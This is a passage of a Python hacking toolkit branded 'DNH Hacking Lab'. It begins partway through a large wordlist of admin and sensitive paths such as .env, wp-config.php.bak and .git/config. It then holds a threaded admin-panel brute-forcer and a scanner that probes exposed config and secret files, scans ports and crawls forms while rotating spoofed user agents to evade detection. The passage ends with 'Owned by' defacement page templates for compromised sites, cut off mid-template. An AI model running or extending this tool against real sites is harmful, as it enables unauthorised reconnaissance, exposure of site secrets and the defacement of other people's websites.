porte','sort','sound','sounds','source','_source','sources','Sources','sox','sp','space','spacer','spain','spam','spamlog.log','spanish','spaw','speakers','spec','special','special_offers','specials','specified','specs','speedtest','spellchecker','sphider','spider','spiders','splash','sponsor','sponsors','spool','sport','sports','Sports','spotlight','spryassets','Spy','spyware','sq','sql','SQL','sqladmin','sql-admin','sqlmanager','sqlnet','sqlweb','squelettes','squelettes-dist','squirrel','squirrelmail','sr','src','_src','srchad','srv','ss','ssfm','ssh','.ssh','sshadmin','ssi','ssl','ssl_check','sslvpn','ssn','sso','ssp_director','ss_vms_admin_sm','st','stackdump','staff','staff_directory','staffs','stage','staging','stale','standalone','standard','standards','star','staradmin','start','starter','startpage','stat','state','statement','statements','states','static','staticpages','statistic','statistics','Statistics','statistik','stats','_stats','Stats','statshistory','status','statusicon','stock','stoneedge','stop','storage','store','store_closed','stored','stores','stories','story','stow','strategy','stream','string','strut','struts','student','students','studio','stuff','style','style_avatars','style_captcha','style_css','style_emoticons','style_images','styles','_styles','stylesheet','stylesheets','sub','subdomains','subject','sub-login','submenus','submissions','submit','submitter','subs','subscribe','subscribed','subscriber','subscribers','subscription','subscriptions','.subversion','success','suche','sucontact','suffix','suggest','suggest-listing','suite','suites','summary','sun','sunos','SUNWmc','super','Super-Admin','supplier','support','Support','supported','support_login','surf','survey','surveys','suspended.page','suupgrade','sv','svc','svn','.svn','svn-base','.svn/entries','svr','sw','swajax1','swf','_swf','.swf','swfobject.js','swfs','switch','sws','synapse','sync','synced','syndication','sys','~sys','~sysadm','sysadmin','~sysadmin','sys-admin','SysAdmin','sysadmin2','SysAdmin2','sysadmins','sysmanager','system','system_admin','system-admin','system_administration','system-administration','systems','system_web','sysuser','szukaj','t','T','t1','t3lib','table','tabs','tag','tagline','tags','tail','talk','talks','tape','tapes','tapestry','tar','tar.bz2','target','tar.gz','tartarus','task','tasks','taxonomy','tb','tcl','te','team','tech','technical','technology','Technology','tel','tele','television','tellafriend','tell_a_friend','tell_friend','temaoversikt','temp','_temp','TEMP','_tempalbums','templ','template','_template','templates','_templates','templates_c','templets','temporal','temporary','temps','term','terminal','terms','termsofuse','terms-of-use','terms_privacy','terrorism','test','~test','_test','test1','test123','test1234','test2','test3','test-cgi','test_db','teste','test-env','testimonial','testimonials','testing','tests','testsite','texis','text','text-base','textobject','textpattern','texts','tgp','tgz','th','thanks','thankyou','thank-you','the','theme','themes','_themes','Themes','thickbox','third-party','this','thread','threadrate','threads','threadtag','thumb','thumbnail','thumbnails','thumbs','thumbs.db','Thumbs.db','ticket','ticket_list','ticket_new','tickets','tienda','tiki','tiles','time','timeline','tinymce','tiny_mce','tip','tips','title','titles','tl','tls','tmp','~tmp','_tmp','TMP','_tmpfileop','tmpl','tmps','tn','tncms','to','toc','today','todel','todo','TODO','toggle','tomcat','tomcat-docs','tool','toolbar','toolkit','tools','tooltip','top','top1','topic','topicadmin','topics','toplist','toplists','topnav','topsites','torrent','torrents','tos','tour','tours','toys','tp','tpl','tpv','tr','trac','trace','traceroute','traces','track','trackback','trackclick','tracker','trackers','tracking','trackpackage','tracks','trade','trademarks','traffic','trailer','trailers','training','trans','transaction','transactions','transfer','transformations','translate','translations','transparent','transport','trap','trash','travel','Travel','treasury','tree','trees','trends','trial','true','trunk','tslib','tsweb','tt','tuning','turbine','tuscany','tutorial','tutorials','tv','tw','twatch','tweak','twiki','twitter','tx','txt','type','typo3','typo3conf','typo3_src','typo3temp','typolight','u','U','ua','ubb','uc','uc_client','ucenter','ucp','uc_server','uddi','uds','ui','uk','umbraco','umbraco_client','umts','uncategorized','under_update','uninstall','union','unix','unlock','unpaid','unreg','unregister','unsafe','unsubscribe','unused','up','upcoming','upd','update','updated','updateinstaller','updater','updates','updates-topic','upgrade','upgrade.readme','upload','uploaded','uploadedfiles','uploadedimages','uploader','uploadfile','upload_file','uploadfiles','upload_files','uploads','ur-admin','urchin','url','urlrewriter','urls','us','US','usa','usage','user','~user','useradmin','userapp','usercontrols','usercp','usercp2','userdir','userfiles','UserFiles','userimages','userinfo','userlist','userlog','userlogin','usermanager','username','usernames','usernote','users','user_upload','usr','usrmgr','usrs','ustats','usuario','usuarios','util','utilities','Utilities','utility','utility_login','utils','v','V','v1','v2','v3','v4','vadmind','validation','validatior','vap','var','vault','vb','vbmodcp','vbs','vbscript','vbscripts','vbseo','vbseocp','vcss','vdsbackup','vector','vehicle','vehiclemakeoffer','vehiclequote','vehicletestdrive','velocity','venda','vendor','vendors','ver','ver1','ver2','version','verwaltung','vfs','vi','viagra','vid','video','Video','videos','view','viewcart','view_cart','viewcvs','viewer','viewfile','viewforum','viewlogin','viewonline','views','viewsource','view-source','viewsvn','viewthread','viewtopic','viewvc','vip','virtual','virus','visit','visitor','visitormessage','vista','vm','vmailadmin','void','voip','vol','volunteer','vote','voted','voter','votes','vp','vpg','vpn','vs','vsadmin','_vti_aut','_vti_bin','_vti_bin/shtml.dll','_vti_bin/_vti_adm/admin.dll','_vti_bin/_vti_aut/author.dll','_vti_cnf','_vti_inf','_vti_log','_vti_map','_vti_pvt','_vti_rpc','_vti_script','_vti_txt','vuln','vvc_display','w','W','w3','w3c','w3svc','W3SVC','W3SVC1','W3SVC2','W3SVC3','wa','wallpaper','wallpapers','wap','war','warenkorb','warez','warn','way-board','wbboard','wbsadmin','wc','wcs','wdav','weather','web','.web','web1','web2','web3','webaccess','webadm','webadmin','WebAdmin','webagent','webalizer','webapp','webapps','webb','webbbs','web-beans','webboard','webcalendar','webcam','webcart','webcast','webcasts','webcgi','webcharts','webchat','web.config','web-console','webctrl_client','webdata','webdav','webdb','webdist','webedit','webfm_send','webhits','webim','webinar','web-inf','WEB-INF','weblog','weblogic','weblogs','webmail','webmaster','~webmaster','webmasters','webpages','webplus','webresource','websearch','webservice','webservices','webshop','website','websites','websphere','websql','webstat','webstats','websvn','webtrends','webusers','web_users','webvpn','webwork','web.xml','wedding','week','weekly','welcome','well','wellcome','werbung','wget','what','whatever','whatnot','whatsnew','white','whitepaper','whitepapers','who','whois','wholesale','whosonline','why','wicket','wide_search','widget','widgets','wifi','wii','wiki','will','win','win32','windows','Windows','wink','winnt','wireless','wishlist','with','wiz','wizard','wizmysqladmin','wml','wolthuis','word','wordpress','work','workarea','workflowtasks','working','workplace','works','workshop','workshops','world','worldpayreturn','worldwide','wow','wp','wp-admin','wp-app','wp-atom','wpau-backup','wp-blog-header','wpcallback','wp-comments','wp-commentsrss2','wp-config','wpcontent','wp-content','wp-cron','wp-dbmanager','wp-feed','wp-icludes','wp-images','wp-includes','wp-links-opml','wp-load','wp-login','wp-mail','wp-pass','wp-rdf','wp-register','wp-rss','wp-rss2','wps','wp-settings','wp-signup','wp-syntax','wp-trackback','wrap','writing','ws','ws-client','wsdl','ws_ftp','WS_FTP','WS_FTP.LOG','wss','wstat','wstats','wt','wtai','wusage','wwhelp','www','~www','_www','www1','www2','www3','wwwboard','wwwjoin','wwwlog','wwwroot','www-sql','wwwstat','wwwstats','wwwthreads','wwwuser','wysiwyg','wysiwygpro','x','X','xajax','xajax_js','xalan','xbox','xcache','xcart','xdb','xd_receiver','xerces','xfer','xhtml','xlogin','xls','xmas','xml','XML','xmlfiles','xmlimporter','xmlrpc','xml-rpc','xmlrpc.php','xmlrpc_server','xmlrpc_server.php','xn','xsl','xslt','xsql','xx','xxx','XXX','xyz','xyzzy','y','yahoo','year','yearly','yesterday','yml','yonetici','yonetim','youtube','yshop','yt','yui','z','zap','zboard','zencart','zend','zero','zeus','zh','zh-cn','zh_CN','zh-tw','zh_TW','zimbra','zip','zipfiles','zips','zoeken','zone','zones','zoom','zope','zorum','zt','admin.html','admin/index.php','admin/login.php','admin/login.html','admin_area/','adminarea','admin-panel','admin_panel','administrator/index.php','administrator/login.php','admin-login','admin-login.php','login.php','login.html','sign-in','signin.php','authenticate','account/login','user/login','control-panel','control_panel','dash','web-admin','site-admin','superadmin','super-admin','wp-admin/','wp-admin/index.php','wp-admin/admin.php','wp-login.php','wp-signup.php','wp-register.php','wp-content/','wp-content/uploads','wp-content/plugins','wp-content/themes','wp-includes/','wp-config.php','wp-config.php.bak','wp-config.bak','wp-config.txt','wp-json','wp-json/wp/v2/users','wp-json/wp/v2/posts','readme.html','license.txt','wp-cron.php','wp-admin/setup-config.php','wp-admin/install.php','wp-admin/upgrade.php','wp-admin/admin-ajax.php','wp-admin/options-general.php','wp-admin/users.php','wp-admin/plugins.php','wp-admin/themes.php','wp-admin/profile.php','wp-admin/edit.php','wp-admin/post-new.php','wp-admin/upload.php','wp-admin/network/','wp-admin/network/setup.php','wp-content/debug.log','wp-content/uploads/','wp-trackback.php','wp-links-opml.php','wp-mail.php','wp-settings.php','wp-blog-header.php','wordpress/wp-admin','wordpress/wp-login.php','blog/wp-admin','blog/wp-login.php','blog/admin','wp-admin/network/admin.php','wp-admin/ms-admin.php','administrator/','administrator/index2.php','administrator/index3.php','administrator/manifests','administrator/components','administrator/modules','administrator/templates','administrator/language','joomla/administrator','joomla/administrator/index.php','joomla/administrator/login.php','index.php?option=com_users','index.php?option=com_login','index.php?option=com_admin','index.php?option=com_config','index.php?option=com_content','index.php?option=com_contact','components/com_users','components/com_admin','administrator/components/com_admin','administrator/components/com_login','configuration.php','configuration.php.bak','configuration.php~','htaccess.txt','web.config.txt','robots.txt.dist','README.txt','administrator/logs','administrator/cache','administrator/backups','templates/system','templates/beez3','templates/protostar','libraries/joomla','libraries/cms','libraries/legacy','plugins/system','plugins/user','plugins/authentication','modules/mod_login','modules/mod_menu','drupal/user','drupal/user/login','user/register','magento/admin','magento/index.php/admin','adminhtml','opencart/admin','opencart/admin/index.php','phpmyadmin/index.php','mysqladmin','mysql-admin','adminer','adminer.php','adminer/index.php','.env','.env.bak','.env.local','.env.production','.git','.git/config','.gitignore','.DS_Store','test.php','debug.php','api/admin','api/v1/admin','api/v2/admin','api/login','graphql','graphiql','swagger','swagger-ui','swagger.json','api-docs','dump.sql','database.sql','backup.sql','db.sql','sitemap_index.xml','cgi-bin/admin','cgi-bin/login','healthz','metrics','actuator','actuator/health','actuator/env','actuator/mappings','api.php','badmin.php','api'
]

# ============================================================
#   BANNER & HELPERS
# ============================================================
BANNER = r"""
██████╗  ███╗   ██╗ ██╗  ██╗
██╔══██╗ ████╗  ██║ ██║  ██║
██║  ██║ ██╔██╗ ██║ ███████║
██║  ██║ ██║╚██╗██║ ██╔══██║
██████╔╝ ██║ ╚████║ ██║  ██║
╚═════╝  ╚═╝  ╚═══╝ ╚═╝  ╚═╝
"""

def _clear():
    sys.stdout.write("\033[3J\033[H\033[2J")
    sys.stdout.flush()

def term_width():
    try:    return os.get_terminal_size().columns
    except OSError: return 60

def banner():
    _clear()
    w = term_width()
    for line in BANNER.strip("\n").split("\n"):
        print(BG + B + line.center(w))
    print((BG + B + "H A C K I N G   L A B").center(w))
    print((G + "Matrix Edition  •  Non-Root  •  v3.7").center(w))
    print((G + "Real Hacking Lab  •  By Dark Net Hacker").center(w))
    print(BG + "═" * w)

def _header(title):
    w = term_width()
    print(f"\n{BG}{B}{'═' * w}{D}")
    print(f"{BG}{B}{title.center(w)}{D}")
    print(f"{BG}{B}{'═' * w}{D}\n")

def ask(prompt):
    try:
        return input(f"{BG}{B}DNH > {D}{W}{prompt}{D}").strip()
    except (KeyboardInterrupt, EOFError):
        print()
        return ""

def _pause():
    print(f"\n{R}[0]{D} Back to Main Menu")
    while True:
        ch = ask("Select option: ")
        if ch == "0" or not ch:
            return
        print(f"{R}[!] Press 0 to go back.{D}")

def splash():
    _clear()
    w = term_width()
    chars = "01DNHACKLAB"
    for _ in range(2):
        _clear()
        for _ in range(10):
            line = "".join(random.choice(chars) if random.random() > 0.3 else " "
                           for _ in range(w))
            print(Fore.GREEN + line + D)
        time.sleep(0.03)
    _clear()
    for i in range(5):
        _clear()
        for line in BANNER.strip("\n").split("\n"):
            print(BG + B + line.center(w))
        bar = "█" * (i + 1) + " " * (5 - i - 1)
        print()
        print((G + f"[{bar}]" + D).center(w + 4))
        print((G + "LOADING DNH MATRIX" + "." * (i % 4)).center(w))
        time.sleep(0.04)
    _clear()

# ============================================================
#   ADMIN PANEL FINDER  •  200 OK ONLY  •  TIMEOUT 8s
# ============================================================
def tool_admin_finder():
    _header("ADMIN PANEL FINDER [200 OK ONLY]")

    if not ADMIN_PATHS:
        print(f"{R}[!]{D} ADMIN_PATHS list is EMPTY!")
        print(f"{Y}[i]{D} Open this script and add your paths near the top:")
        print(f"{C}    ADMIN_PATHS = ['admin', 'login.php', 'panel/']{D}")
        _pause(); return

    print(f"{Y}[i]{D} Only 200 OK responses shown")
    print(f"{Y}[i]{D} Paths starting with ~ _ . @ are auto-skipped")
    print(f"{Y}[i]{D} Timeout: 8s  |  60 workers\n")

    raw = ask("Target URL: ")
    if not raw:
        return
    if not raw.startswith(("http://", "https://")):
        raw = "https://" + raw
    base = raw.rstrip("/")

    paths, seen = [], set()
    for p in ADMIN_PATHS:
        p = p.strip()
        if not p or p in seen:            continue
        if p[0] in "~_.@#%&*":            continue
        seen.add(p); paths.append(p)

    if not paths:
        print(f"\n{R}[!]{D} No valid paths after filtering.")
        _pause(); return

    print(f"\n{G}[*]{D} Target  : {base}")
    print(f"{G}[*]{D} Paths   : {len(paths)}")
    print(f"{G}[*]{D} Filter  : 200 OK only\n")

    session = requests.Session()
    adapter = requests.adapters.HTTPAdapter(
        pool_connections=60, pool_maxsize=60, max_retries=0)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (DNH-Matrix-Scanner/3.7)",
        "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
    })

    found, lock = [], threading.Lock()
    done = {"n": 0}
    stop = threading.Event()
    t0 = time.time()

    def probe(path):
        if stop.is_set(): return None
        url = f"{base}/{path}"
        try:
            r = session.get(url, timeout=8, allow_redirects=False, verify=False)
            if r.status_code == 200:
                return (url, len(r.content))
        except Exception:
            pass
        return None

    try:
        with concurrent.futures.ThreadPoolExecutor(max_workers=60) as ex:
            futures = {ex.submit(probe, p): p for p in paths}
            for f in concurrent.futures.as_completed(futures):
                if stop.is_set(): break
                res = f.result()
                with lock:
                    done["n"] += 1
                    if res:
                        url, size = res
                        found.append((url, size))
                        print(f"  {BG}[200]{D} {url}  ({size} bytes)")
                    if done["n"] % 20 == 0:
                        sys.stdout.write(
                            f"\r{G}[*]{D} {done['n']}/{len(paths)} "
                            f"| Found: {len(found)}   ")
                        sys.stdout.flush()
    except KeyboardInterrupt:
        stop.set()
        print(f"\n{Y}[!]{D} Stopped by user.")
    finally:
        session.close()

    dt = time.time() - t0
    sys.stdout.write("\r" + " " * 80 + "\r")
    sys.stdout.flush()

    print(f"\n{BG}╔══ VALID ADMINS (200 OK) ══╗{D}")
    if found:
        for url, size in found:
            print(f"  {G}[+]{D} {url}   ({size}b)")
    else:
        print(f"  {Y}No 200 OK admin panels found.{D}")
    print(f"\n{G}[✓]{D} {len(found)} valid / {done['n']} scanned in {dt:.1f}s")

    _pause()

# ============================================================
#   VULNERABILITY SCANNER  •  v3.7  •  PARALLEL
# ============================================================
SEC_HEADERS = [
    "Strict-Transport-Security", "Content-Security-Policy",
    "X-Frame-Options", "X-Content-Type-Options",
    "Referrer-Policy", "Permissions-Policy",
]
EXPOSED_FILES = [
    ".git/config", ".env", "robots.txt", "backup.zip",
    "backup.sql", "phpinfo.php", "server-status",
    ".htaccess", "config.php.bak", "web.config",
]
COMMON_PORTS = [21, 22, 23, 25, 80, 443, 3306, 5432, 6379, 8080, 8443]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/118.0",
]

def _get_random_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
        "Cache-Control": "no-cache",
    }

def _get_session_with_retries():
    session = requests.Session()
    retries = Retry(
        total=3,
        backoff_factor=1,
        status_forcelist=[500, 502, 503, 504, 429],
        allowed_methods=["GET"]
    )
    adapter = HTTPAdapter(max_retries=retries,
                          pool_connections=50, pool_maxsize=50)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    return session

def _port_scan(host):
    open_ports = []
    def _one(p):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1.5)
        try:
            if s.connect_ex((host, p)) == 0: return p
        except Exception: pass
        finally: s.close()
        return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=len(COMMON_PORTS)) as ex:
        for r in ex.map(_one, COMMON_PORTS):
            if r: open_ports.append(r)
    return sorted(open_ports)

def _find_url_params(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if params:
        print(f"{G}  [+] URL Parameters Found:{D}")
        for k, v in params.items():
            print(f"{Y}     -> {k} = {v[0]}{D}")

def _find_forms(url, session):
    try:
        r = session.get(url, headers=_get_random_headers(), timeout=20, verify=False)
        r.raise_for_status()
        soup = BeautifulSoup(r.text, "html.parser")
        forms = soup.find_all("form")
        if forms:
            print(f"{G}  [+] Forms Detected: {len(forms)}{D}")
        for form in forms:
            action = form.get("action")
            method = form.get("method", "GET").upper()
            action_url = urljoin(url, action) if action else url
            print(f"{C}  --- FORM TARGET ---{D}")
            print(f"{Y}  Action : {action_url}")
            print(f"  Method : {method}{D}")
            for inp in form.find_all("input"):
                name = inp.get("name")
                typ  = inp.get("type")
                if name:
                    print(f"{G}  Input  -> {name} ({typ}){D}")
    except requests.exceptions.SSLError:
        print(f"{R}  [!] SSL Error{D}")
    except requests.exceptions.ConnectionError as e:
        print(f"{R}  [!] Connection failed: {e}{D}")
    except requests.exceptions.Timeout:
        print(f"{R}  [!] Request timeout{D}")
    except requests.exceptions.HTTPError as e:
        print(f"{R}  [!] HTTP {e.response.status_code} - Blocked{D}")
    except Exception as e:
        print(f"{R}  [!] Form parsing failed: {e}{D}")

def _crawl(url, depth, session, visited, stop, ex):
    if depth == 0 or url in visited or stop.is_set():
        return
    visited.add(url)

    print(f"\n{C}{B}[ SCANNING ] {url}{D}")
    _find_url_params(url)
    _find_forms(url, session)

    time.sleep(random.uniform(0.3, 0.8))

    try:
        r = session.get(url, headers=_get_random_headers(), timeout=20, verify=False)
        r.raise_for_status()
        soup = BeautifulSoup(r.text, "html.parser")
        subs = []
        for link in soup.find_all("a", href=True):
            new_url = urljoin(url, link["href"])
            if urlparse(new_url).netloc == urlparse(url).netloc:
                subs.append(new_url)
        futs = [ex.submit(_crawl, u, depth - 1, session, visited, stop, ex)
                for u in subs]
        for f in futs:
            try: f.result(timeout=60)
            except Exception: pass
    except requests.exceptions.ConnectionError as e:
        print(f"{R}  [!] Crawl blocked: {e}{D}")
    except requests.exceptions.Timeout:
        print(f"{R}  [!] Crawl timeout{D}")
    except requests.exceptions.HTTPError as e:
        print(f"{R}  [!] HTTP {e.response.status_code} - Access denied{D}")
    except Exception as e:
        print(f"{R}  [!] Crawl error: {e}{D}")

def _deep_scan_single(base):
    print(f"\n{BG}╔══ SCANNING TARGET: {base} ══╗{D}")

    host = base.split("://", 1)[1].split("/")[0].split(":")[0]
    ip_addr = None
    try:
        ip_addr = socket.gethostbyname(host)
        print(f"{G}[✓]{D} Real IP     : {C}{ip_addr}{D}")
    except Exception as e:
        print(f"{R}[!]{D} Could not resolve IP: {e}")

    session = _get_session_with_retries()
    try:
        r = session.get(base, headers=_get_random_headers(), timeout=15, verify=False)
        print(f"{G}[✓]{D} Status      : {r.status_code}")
        print(f"{G}[✓]{D} Server      : {r.headers.get('Server', '?')}")
        print(f"{G}[✓]{D} Powered-By  : {r.headers.get('X-Powered-By', 'not disclosed')}")

        html_text = r.text.lower()
        if "index of /" in html_text or "directory listing for" in html_text:
            print(f"  {Y}[VULN]{D} Open Directory Listing Detected (Root)")
        else:
            print(f"  {G}[OK]{D} No obvious open directory at root")

        print(f"\n{BG}[*] Security Headers:{D}")
        for h in SEC_HEADERS:
            if h in r.headers:
                print(f"  {G}[OK]{D}      {h}")
            else:
                print(f"  {Y}[MISSING]{D} {h}")

        print(f"\n{BG}[*] Exposed Files & Open Dirs (parallel):{D}")
        any_exposed = {"v": False}
        lock = threading.Lock()

        def _check_file(p):
            x_url = f"{base}/{p}"
            try:
                x = session.get(x_url, headers=_get_random_headers(),
                                timeout=8, verify=False)
                if x.status_code == 200:
                    with lock:
                        print(f"  {Y}[FOUND]{D} {x_url} ({len(x.content)} bytes)")
                        any_exposed["v"] = True
                        if "index of /" in x.text.lower():
                            print(f"    {Y}-> Open Directory!{D}")
            except Exception:
                pass

        with concurrent.futures.ThreadPoolExecutor(max_workers=len(EXPOSED_FILES)) as ex:
            list(ex.map(_check_file, EXPOSED_FILES))
        if not any_exposed["v"]:
            print(f"  {G}[clean]{D} no obvious exposed files")

        if ip_addr:
            print(f"\n{BG}[*] Port Scan ({ip_addr}):{D}")
            ports = _port_scan(ip_addr)
            if ports:
                for p in ports:
                    print(f"  {Y}[OPEN]{D} {p}")
            else:
                print(f"  {G}[none]{D} of common ports reachable")

        print(f"\n{BG}[*] Deep Crawl (params + forms — parallel):{D}")
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
            _crawl(base, depth=2, session=session, visited=set(),
                   stop=threading.Event(), ex=ex)

    except Exception as e:
        print(f"{R}[!]{D} Failed to connect to target: {e}")
    finally:
        session.close()

def tool_vuln_scanner():
    _header("VULNERABILITY SCANNER  •  v3.7")
    target_in = ask("Target URL : ")
    if not target_in: return

    targets = []
    if os.path.isfile(target_in):
        print(f"{Y}[i]{D} Reading targets from file...")
        try:
            with open(target_in, 'r', encoding="utf-8", errors="ignore") as f:
                targets = [l.strip() for l in f if l.strip() and not l.startswith('#')]
        except Exception as e:
            print(f"{R}[!]{D} File read error: {e}")
            _pause(); return
    else:
        targets = [target_in]

    if not targets:
        print(f"{R}[!]{D} No targets found.")
        _pause(); return

    for url in targets:
        if not url.startswith(("http://", "https://")):
            url = "https://" + url
        base = url.rstrip("/")
        try:
            _deep_scan_single(base)
        except KeyboardInterrupt:
            print(f"\n{Y}[!]{D} Interrupted."); break

    _pause()

# ============================================================
#   DEFACE PAGE MAKER (8 Pro Fullscreen Templates)
# ============================================================
_AV = """<div class="avatar-wrap"><img class="avatar" src="{img}" alt="avatar" onerror="this.parentElement.style.display='none'"></div>"""

TPL_NEON_GREEN = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Owned by {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;height:100%;overflow:hidden}}
body{{min-height:100dvh;display:grid;place-items:center;background:radial-gradient(circle at 50% 50%,#001a00 0%,#000 70%);color:#00ff41;font-family:'Courier New',monospace;text-align:center;padding:clamp(15px,4vw,40px)}}
.stage{{display:flex;flex-direction:column;align-items:center;justify-content:center;max-width:min(90vw,900px);gap:clamp(12px,2.5vh,28px)}}
.avatar-wrap{{width:clamp(90px,18vw,180px);height:clamp(90px,18vw,180px);border-radius:50%;padding:4px;background:conic-gradient(from 0deg,#00ff41,#0f8,#00ff41);animation:spin 6s linear infinite;filter:drop-shadow(0 0 20px #00ff41)}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{font-size:clamp(2.2rem,11vw,8rem);line-height:1;letter-spacing:clamp(1px,.5vw,6px);font-weight:900;text-transform:uppercase;background:linear-gradient(180deg,#fff,#00ff41 40%,#004400);-webkit-background-clip:text;background-clip:text;color:transparent;filter:drop-shadow(0 0 25px #00ff41);animation:flicker 2.5s infinite}}
@keyframes flicker{{0%,19%,21%,23%,25%,54%,56%,100%{{opacity:1}}20%,22%,24%,55%{{opacity:.35}}}}
p{{font-size:clamp(.95rem,3.5vw,1.6rem);color:#9f9;max-width:80ch;line-height:1.5}}
.sub{{font-size:clamp(.6rem,2.3vw,.95rem);color:#0a0;letter-spacing:.4em;text-transform:uppercase}}
.scan{{position:fixed;inset:0 0 auto 0;height:4px;background:linear-gradient(90deg,transparent,#00ff41,transparent);animation:scan 3s linear infinite;z-index:9;pointer-events:none}}
@keyframes scan{{0%{{transform:translateY(0)}}100%{{transform:translateY(100vh)}}}}
</style></head><body><div class="scan"></div>
<div class="stage">{avatar}<h1>{hacker}</h1><p>{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div></div></body></html>"""

TPL_MATRIX = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Owned by {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;height:100%;overflow:hidden}}
body{{background:#000;color:#0f0;font-family:'Courier New',monospace}}
canvas{{position:fixed;inset:0;width:100%;height:100%;z-index:0}}
.content{{position:relative;z-index:2;min-height:100dvh;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;gap:clamp(12px,2.5vh,28px);padding:clamp(15px,4vw,40px)}}
.avatar-wrap{{width:clamp(90px,18vw,180px);height:clamp(90px,18vw,180px);border-radius:50%;padding:4px;background:conic-gradient(from 0deg,#0f0,#000,#0f0);animation:spin 6s linear infinite;filter:drop-shadow(0 0 20px #0f0)}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{font-size:clamp(2.2rem,11vw,8rem);line-height:1;letter-spacing:clamp(1px,.5vw,6px);font-weight:900;text-transform:uppercase;color:#0f0;text-shadow:0 0 20px #0f0,0 0 60px #0f0,0 0 90px #060;animation:blink 1.5s infinite}}
@keyframes blink{{50%{{opacity:.65}}}}
p{{font-size:clamp(.95rem,3.5vw,1.6rem);color:#fff;max-width:80ch;line-height:1.5}}
.sub{{font-size:clamp(.6rem,2.3vw,.95rem);color:#0a0;letter-spacing:.4em;text-transform:uppercase}}
</style></head><body>
<canvas id="m"></canvas>
<div class="content">{avatar}<h1>{hacker}</h1><p>{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div></div>
<script>
const c=document.getElementById('m'),x=c.getContext('2d');
let cols,y;
function resize(){{c.width=innerWidth;c.height=innerHeight;cols=Math.floor(c.width/16);y=Array(cols).fill(0);}}
resize();addEventListener('resize',resize);
const chars='DNHHACKINGLAB0123456789'.split('');
setInterval(()=>{{x.fillStyle='rgba(0,0,0,.06)';x.fillRect(0,0,c.width,c.height);
x.fillStyle='#0f0';x.font='16px monospace';
y.forEach((v,i)=>{{x.fillText(chars[Math.random()*chars.length|0],i*16,v);
y[i]=(v>c.height&&Math.random()>0.975)?0:v+16;}});}},50);
</script></body></html>"""

TPL_GLITCH = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Owned by {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;height:100%;overflow:hidden}}
body{{min-height:100dvh;display:grid;place-items:center;background:radial-gradient(circle,#001400,#000);color:#00ff41;font-family:'Courier New',monospace;text-align:center;padding:clamp(15px,4vw,40px)}}
.stage{{display:flex;flex-direction:column;align-items:center;justify-content:center;max-width:min(90vw,900px);gap:clamp(12px,2.5vh,28px)}}
.avatar-wrap{{width:clamp(90px,18vw,180px);height:clamp(90px,18vw,180px);border-radius:50%;padding:4px;background:conic-gradient(from 0deg,#00ff41,#0f8,#00ff41);animation:spin 6s linear infinite;filter:drop-shadow(0 0 20px #00ff41)}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{position:relative;font-size:clamp(2.2rem,11vw,8rem);line-height:1;letter-spacing:clamp(1px,.5vw,6px);font-weight:900;text-transform:uppercase;color:#00ff41;text-shadow:0 0 25px #00ff41;animation:skew 3s infinite}}
@keyframes skew{{0%,100%{{transform:skewX(0)}}25%{{transform:skewX(-6deg)}}50%{{transform:skewX(6deg)}}75%{{transform:skewX(-3deg)}}}}
h1::before,h1::after{{content:'{hacker}';position:absolute;inset:0;background:transparent;overflow:hidden;pointer-events:none}}
h1::before{{color:#0ff;animation:g1 2s infinite;clip-path:inset(0 0 55% 0);transform:translateX(-3px)}}
h1::after{{color:#f0f;animation:g2 2s infinite;clip-path:inset(55% 0 0 0);transform:translateX(3px)}}
@keyframes g1{{0%,100%{{transform:translate(-3px,0)}}50%{{transform:translate(3px,-2px)}}}}
@keyframes g2{{0%,100%{{transform:translate(3px,0)}}50%{{transform:translate(-3px,2px)}}}}
p{{font-size:clamp(.95rem,3.5vw,1.6rem);color:#9f9;max-width:80ch;line-height:1.5}}
